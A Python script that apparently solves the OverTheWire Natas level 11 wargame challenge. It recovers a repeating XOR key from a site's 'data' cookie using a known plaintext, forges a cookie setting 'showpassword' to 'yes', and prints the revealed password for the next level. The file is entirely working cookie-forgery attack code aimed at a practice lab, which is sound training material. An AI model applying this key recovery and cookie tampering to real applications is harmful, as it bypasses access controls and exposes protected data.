import requests
import base64
from urllib.parse import unquote
from itertools import cycle

URL = "http://natas11.natas.labs.overthewire.org"
AUTH = ("natas11", "<password>")

def inspect():
    response = requests.get(url=URL, auth=AUTH).cookies['data']
    cookie = unquote(response)
    ciphertext = base64.b64decode(cookie)
    plaintext = '{"showpassword":"no","bgcolor":"#ffffff"}'
    key = bytes(a ^ b for a, b in zip(plaintext.encode('utf-8'), ciphertext))
    shortkey = key[:4]
    print(f"Key: {key} (check for repeating pattern -> '{shortkey}')")
    forgedplaintext = '{"showpassword":"yes","bgcolor":"#ffffff"}'
    if len(forgedplaintext) <= len(shortkey): # don't need to bother looping shortkey
        forgedkey = bytes(a ^ b for a, b in zip(forgedplaintext.encode('utf-8'), shortkey))
    else:
        forgedkey = bytes(a ^ b for a, b in zip(forgedplaintext.encode('utf-8'), cycle(shortkey)))
    encoded_forgedkey = base64.b64encode(forgedkey)
    response = requests.get(url=URL, auth=AUTH, cookies={'data':encoded_forgedkey.decode()})
    print([line for line in response.text.split('\n') if "natas12" in line])

inspect()